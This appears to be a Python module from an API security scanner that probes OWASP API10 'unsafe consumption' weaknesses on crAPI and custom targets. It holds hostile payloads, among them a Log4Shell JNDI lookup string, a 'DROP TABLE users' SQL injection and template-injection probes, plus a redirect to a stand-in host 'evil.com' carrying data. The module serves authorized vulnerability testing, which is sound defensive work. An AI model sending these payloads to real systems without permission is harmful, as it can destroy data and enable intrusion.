from modules.base_module import BaseModule, Finding
from modules.generic_strategies import GenericStrategiesMixin
from typing import List


class UnsafeConsumptionModule(GenericStrategiesMixin, BaseModule):
    OWASP_ID = "API10:2023"
    OWASP_NAME = "Unsafe Consumption of APIs"

    INJECTION_PAYLOADS = [
        "${jndi:ldap://astra-scan.invalid/a}",
        "'; DROP TABLE users; --",
        "${7*7}",
        "{{7*7}}",
    ]

    def run(self, endpoints=None) -> List[Finding]:
        print(f"\n   {self.OWASP_ID}  {self.OWASP_NAME} ")
        owner_token = self.auth.get_token("user_a")
        if not owner_token:
            print("  [!] No token available  skipping")
            return self.findings

        target_type = self.config.target.target_type

        if target_type == "crapi":
            self._test_crapi_unsafe_consumption(owner_token)
        elif target_type == "custom":
            self._test_custom_unsafe(owner_token)

        # Generic endpoint-driven test  runs on any target
        self.generic_unsafe_consumption(endpoints, owner_token)

        if not self.findings:
            print("  [+] No Unsafe API Consumption issues detected")
        return self.findings

    def _test_crapi_unsafe_consumption(self, token: str):
       
        print("  [*] Testing unsafe API consumption on crAPI...")

        
        self._test_mechanic_api_unsafe(token)
        self._test_post_stored_injection(token)

    def _test_mechanic_api_unsafe(self, token: str):
       
        print("  [*] Testing mechanic_api unsanitized external content (API10)...")

        vehicle_id = self._get_vehicle_id(token)
        if not vehicle_id:
            print("  [!] Could not get vehicle ID  skipping mechanic API10 test")
            return

        attack_payload = {
            "mechanic_code": "TRAC_JHN",
            "problem_details": "API10 test  unsafe third party consumption",
            "vehicle_id": vehicle_id,
            "mechanic_api": "https://www.google.com",
        }

        http_resp = self.requester.post(
            "/workshop/api/merchant/contact_mechanic",
            body=attack_payload, token=token,
        )

        if http_resp and http_resp.status_code == 200:
            response_body = http_resp.text.lower()

            google_indicators = [
                "google", "doctype html", "<html", "<!doctype",
                "www.google.com", "googleapis", "gstatic",
            ]
            is_match = [idx for idx in google_indicators if idx in response_body]

            if is_match:
                self.add_finding(
                    title="Unsafe Consumption  External API response returned without sanitization",
                    severity="High",
                    endpoint="/workshop/api/merchant/contact_mechanic",
                    method="POST",
                    evidence={
                        "external_url": "https://www.google.com",
                        "field": "mechanic_api",
                        "external_content_indicators": is_match,
                        "response_preview": http_resp.text[:400],
                        "vulnerability_class": (
                            "API10: Server fetches third-party URL content and "
                            "returns it directly without validation or sanitization. "
                            "Attacker can supply malicious API URL that returns "
                            "harmful content injected into application responses."
                        ),
                        "difference_from_api7": (
                            "API7 = Server makes the request (SSRF). "
                            "API10 = Server blindly trusts and returns "
                            "the third-party response content without sanitizing it."
                        ),
                    },
                    description=(
                        "The API fetches content from a third-party URL (mechanic_api) "
                        "and returns it directly in the response without validation. "
                        "An attacker can supply a malicious URL that returns harmful "
                        "content, which gets injected into the application's response."
                    ),
                    remediation=(
                        "Never return raw third-party API responses to clients. "
                        "Validate and sanitize all external content before use. "
                        "Use strict schema validation on third-party responses. "
                        "Only consume data from pre-approved, trusted API sources."
                    ),
                )
                self.print_finding(self.findings[-1])

    def _test_post_stored_injection(self, token: str):
        print("  [*] Testing community post content stored unsanitized...")

        vehicle_uuid = self._get_vehicle_uuid(token)

        for attack_payload in self.INJECTION_PAYLOADS[:2]:
           
            post_body = {"content": attack_payload}
            if vehicle_uuid:
                post_body["vehicleId"] = vehicle_uuid

            resp_create = self.requester.post(
                "/community/api/v2/community/posts",
                body=post_body, token=token,
            )

            if not resp_create or resp_create.status_code not in [200, 201]:
                continue

            
            post_ref = None
            try:
                response_data = resp_create.json()
                post_ref = str(
                    response_data.get("id") or response_data.get("_id") or
                    response_data.get("postId") or ""
                )
            except Exception:
                pass

            
            if post_ref:
                resp_get = self.requester.get(
                    f"/community/api/v2/community/posts/{post_ref}",
                    token=token,
                )
                if resp_get and resp_get.status_code == 200:
                    if attack_payload in resp_get.text:
                        self.add_finding(
                            title="Unsafe Consumption  Injection payload stored and returned unsanitized",
                            severity="High",
                            endpoint="/community/api/v2/community/posts",
                            method="POST",
                            evidence={
                                "payload": attack_payload,
                                "field": "content",
                                "post_id": post_ref,
                                "stored_unsanitized": True,
                                "create_status": resp_create.status_code,
                                "get_status": resp_get.status_code,
                                "response_preview": resp_get.text[:300],
                                "attack_scenario": (
                                    "Unsafe Consumption  injection payload stored in "
                                    "database and returned to ALL users viewing the "
                                    "community feed without validation"
                                ),
                            },
                            description=(
                                "Community posts accept and store injection payloads "
                                "without sanitization. Content is returned to all users "
                                "without validation, enabling injection attacks against "
                                "API consumers (unsafe consumption of API data)."
                            ),
                            remediation=(
                                "Validate and sanitize all data before storage and "
                                "before returning it to consumers. Treat data from "
                                "clients and upstream APIs as untrusted. Apply strict "
                                "output schema validation on API responses."
                            ),
                        )
                        self.print_finding(self.findings[-1])
                        return

            
            recent = self.requester.get(
                "/community/api/v2/community/posts/recent", token=token
            )
            if recent and recent.status_code == 200 and attack_payload in recent.text:
                self.add_finding(
                    title="Unsafe Consumption  Injection payload in community feed",
                    severity="High",
                    endpoint="/community/api/v2/community/posts/recent",
                    method="GET",
                    evidence={
                        "payload": attack_payload,
                        "found_in_feed": True,
                        "feed_preview": recent.text[:300],
                    },
                    description="Injection payload stored in feed without sanitization.",
                    remediation="Sanitize user content before storage and display.",
                )
                self.print_finding(self.findings[-1])
                return

    def _get_vehicle_id(self, token: str):
        """Get vehicle ID (numeric/uuid) for mechanic request."""
        http_resp = self.requester.get(
            "/identity/api/v2/vehicle/vehicles", token=token
        )
        if http_resp and http_resp.status_code == 200:
            try:
                vehicle_list = http_resp.json()
                if vehicle_list:
                    return str(vehicle_list[0].get("id", ""))
            except Exception:
                pass
        return None

    def _get_vehicle_uuid(self, token: str):
        
        http_resp = self.requester.get(
            "/identity/api/v2/vehicle/vehicles", token=token
        )
        if http_resp and http_resp.status_code == 200:
            try:
                vehicle_list = http_resp.json()
                if vehicle_list:
                    return vehicle_list[0].get("uuid")
            except Exception:
                pass
        return None

    def _test_custom_unsafe(self, token: str):
        """Custom API payment metadata reflection."""
        print("  [*] Testing unsafe consumption on Custom API...")

        for attack_payload in self.INJECTION_PAYLOADS[:2]:
            http_resp = self.requester.post(
                "/payments/process",
                body={
                    "amount": 100,
                    "rental_id": 1,
                    "metadata": {
                        "note": attack_payload,
                        "redirect": f"http://evil.com?data={attack_payload}",
                    },
                },
                token=token,
            )

            if http_resp and http_resp.status_code == 200:
                if attack_payload in http_resp.text:
                    self.add_finding(
                        title="Unsafe Consumption  Payment metadata reflected unsanitized",
                        severity="High",
                        endpoint="/payments/process",
                        method="POST",
                        evidence={
                            "payload": attack_payload,
                            "field": "metadata",
                            "reflected": True,
                            "response_preview": http_resp.text[:300],
                        },
                        description=(
                            "Payment endpoint reflects user-supplied metadata back "
                            "in response without sanitization  unsafe consumption pattern."
                        ),
                        remediation=(
                            "Never reflect user data without sanitization. "
                            "Validate all inputs and outputs."
                        ),
                    )
                    self.print_finding(self.findings[-1])
                    return
